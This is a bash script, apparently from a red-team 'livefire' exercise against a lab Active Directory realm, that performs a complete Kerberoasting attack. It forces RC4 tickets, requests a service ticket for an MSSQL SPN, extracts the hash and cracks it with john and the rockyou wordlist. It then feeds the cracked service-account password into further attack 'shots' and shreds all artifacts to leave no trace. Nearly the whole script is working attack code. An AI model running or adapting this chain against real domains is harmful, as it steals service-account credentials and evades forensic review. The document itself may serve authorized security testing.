#!/bin/bash
# rt_chain.sh — MIT krb5 TGS 链 + shots 5-7 + shred（Wave A · livefire-enhancement-20270102 · Kali）
# 链序：keytab kinit → kvno(etype23) → ccache 提取 john 哈希 → rockyou 破解 → authfile → 框架 validate/深化发 → 全临时物 shred
# 凭据纪律：破解口令只存本会话变量 + /tmp/rt_svc.auth（600 · 用后 shred）；零回显零入库
set -u
REPO=/tmp/rt_ad_repo
export KRB5CCNAME=/tmp/rt_ccache
export KRB5_CONFIG=/tmp/rt_krb5.conf

cat > /tmp/rt_krb5.conf <<'KRBEOF'
[libdefaults]
  default_realm = ADLAB.LAN
  default_tkt_enctypes = arcfour-hmac-md5
  default_tgs_enctypes = arcfour-hmac-md5
  rdns = false
  udp_preference_limit = 1
[realms]
  ADLAB.LAN = {
    kdc = 192.168.40.185
    admin_server = 192.168.40.185
  }
[domain_realm]
  .adlab.lan = ADLAB.LAN
  adlab.lan = ADLAB.LAN
KRBEOF

kinit -kt /tmp/rt_intern.keytab intern_dev@ADLAB.LAN || { echo "CHAIN_FAIL kinit rc=$?"; exit 1; }
kvno MSSQLSvc/dc01.adlab.lan:1433 > /tmp/rt_kvno.log 2>&1 || { echo "CHAIN_FAIL kvno"; cat /tmp/rt_kvno.log; exit 1; }
grep -q "aes" /tmp/rt_kvno.log && echo "WARN: kvno 报 aes（期望 arcfour/etype 23）"

python3 "$REPO/.planning/spike/livefire_w2valid_20270102/rt_extract.py" "$KRB5CCNAME" svc_report ADLAB.LAN 'MSSQLSvc/dc01.adlab.lan~1433' > /tmp/rt_tgs.hash 2>/tmp/rt_extract.err \
  || { echo "CHAIN_FAIL extract"; cat /tmp/rt_extract.err; exit 1; }
[ -s /tmp/rt_tgs.hash ] || { echo "CHAIN_FAIL extract empty"; exit 1; }
echo "EXTRACT: 1 hash written (etype 23)"

rm -f /tmp/rt_john.pot
john --format=krb5tgs --wordlist=/usr/share/wordlists/rockyou.txt --pot=/tmp/rt_john.pot /tmp/rt_tgs.hash > /tmp/rt_john.log 2>&1
CRACKED=$(john --show /tmp/rt_tgs.hash --pot=/tmp/rt_john.pot 2>/dev/null | head -1 | sed 's/ (.*)$//')
if [ -z "$CRACKED" ]; then echo "CHAIN_FAIL crack"; tail -3 /tmp/rt_john.log; exit 1; fi
echo "CRACKED: 1 password hash cracked, 0 left"

printf 'username = svc_report\npassword = %s\n' "$CRACKED" > /tmp/rt_svc.auth
chmod 600 /tmp/rt_svc.auth

cd "$REPO" || { echo "CHAIN_FAIL repo"; exit 1; }
python3 .planning/spike/livefire_w2valid_20270102/run_wave.py --shots 5,6,7
MRC=$?
ls .planning/spike/livefire_w2valid_20270102/asr_metering_w2a.json >/dev/null 2>&1 && echo "METERING: written" || echo "METERING: missing"

# 收口 shred（M4R2 卫生先例：临时物全清 0 残留）
shred -u /tmp/rt_svc.auth /tmp/rt_tgs.hash /tmp/rt_extract.err /tmp/rt_john.pot \
      /tmp/rt_intern.keytab /tmp/rt_krb5.conf "$KRB5CCNAME" /tmp/rt_kvno.log /tmp/rt_john.log 2>/dev/null
kdestroy 2>/dev/null
echo "CHAIN_DONE rc=$MRC"
exit $MRC
